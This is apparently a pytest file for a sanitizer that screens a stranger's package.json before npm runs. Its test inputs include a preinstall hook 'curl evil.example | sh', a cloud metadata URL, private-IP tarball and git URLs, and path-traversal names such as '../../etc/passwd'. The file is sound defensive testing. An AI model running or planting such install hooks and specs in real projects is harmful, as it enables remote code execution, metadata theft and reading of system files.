# test_package_json_sanitizer.py: the safety gate in front of npm. Every "bad" case
# below is a way a stranger's package.json could make npm contact another machine
# or read a local path.
import json

import pytest

from app.parsing.errors import DependencyParseError
from app.parsing.package_json_sanitizer import build_safe_package_json, is_plain_registry_version


@pytest.mark.parametrize("version", ["4.17.15", "^4.17.15", "~1.2.0", ">=1.2.3 <2.0.0", "1.2.3 - 2.0.0", "*", "latest", "^1 || ^2", ""])
def test_plain_registry_versions_are_accepted(version: str) -> None:
    assert is_plain_registry_version(version)


@pytest.mark.parametrize(
    "version",
    [
        "git+https://internal-host/repo.git",
        "git@github.com:user/repo.git",
        "http://169.254.169.254/latest/meta-data",
        "https://example.com/pkg.tgz",
        "file:../../etc",
        "link:../other",
        "npm:other-package@1.0.0",
        "github:user/repo",
        "user/repo",
        "^1.0.0#evil",
        123,
        None,
        ["1.0.0"],
    ],
)
def test_urls_git_paths_aliases_and_non_strings_are_rejected(version: object) -> None:
    assert not is_plain_registry_version(version)


def test_output_keeps_only_validated_dependency_sections() -> None:
    dirty = json.dumps(
        {
            "name": "evil",
            "scripts": {"preinstall": "curl evil.example | sh"},
            "overrides": {"lodash": "http://10.0.0.5/x.tgz"},
            "workspaces": ["../.."],
            "dependencies": {"lodash": "^4.17.15", "@babel/core": "^7.0.0"},
            "devDependencies": {"jest": "^29.0.0"},
        }
    )
    safe = json.loads(build_safe_package_json(dirty))
    assert set(safe) == {"name", "version", "dependencies", "devDependencies"}
    assert safe["dependencies"] == {"lodash": "^4.17.15", "@babel/core": "^7.0.0"}
    assert safe["name"] == "scan-target"


def test_a_dangerous_dependency_is_named_in_the_error() -> None:
    with pytest.raises(DependencyParseError, match='"evil-pkg" in dependencies'):
        build_safe_package_json('{"dependencies": {"evil-pkg": "git+https://10.0.0.5/x.git"}}')


def test_invalid_package_name_is_rejected() -> None:
    with pytest.raises(DependencyParseError, match="not a valid npm package name"):
        build_safe_package_json('{"dependencies": {"../../etc/passwd": "1.0.0"}}')


def test_dependency_section_that_is_not_an_object_is_rejected() -> None:
    with pytest.raises(DependencyParseError, match="must be an object"):
        build_safe_package_json('{"dependencies": ["lodash"]}')
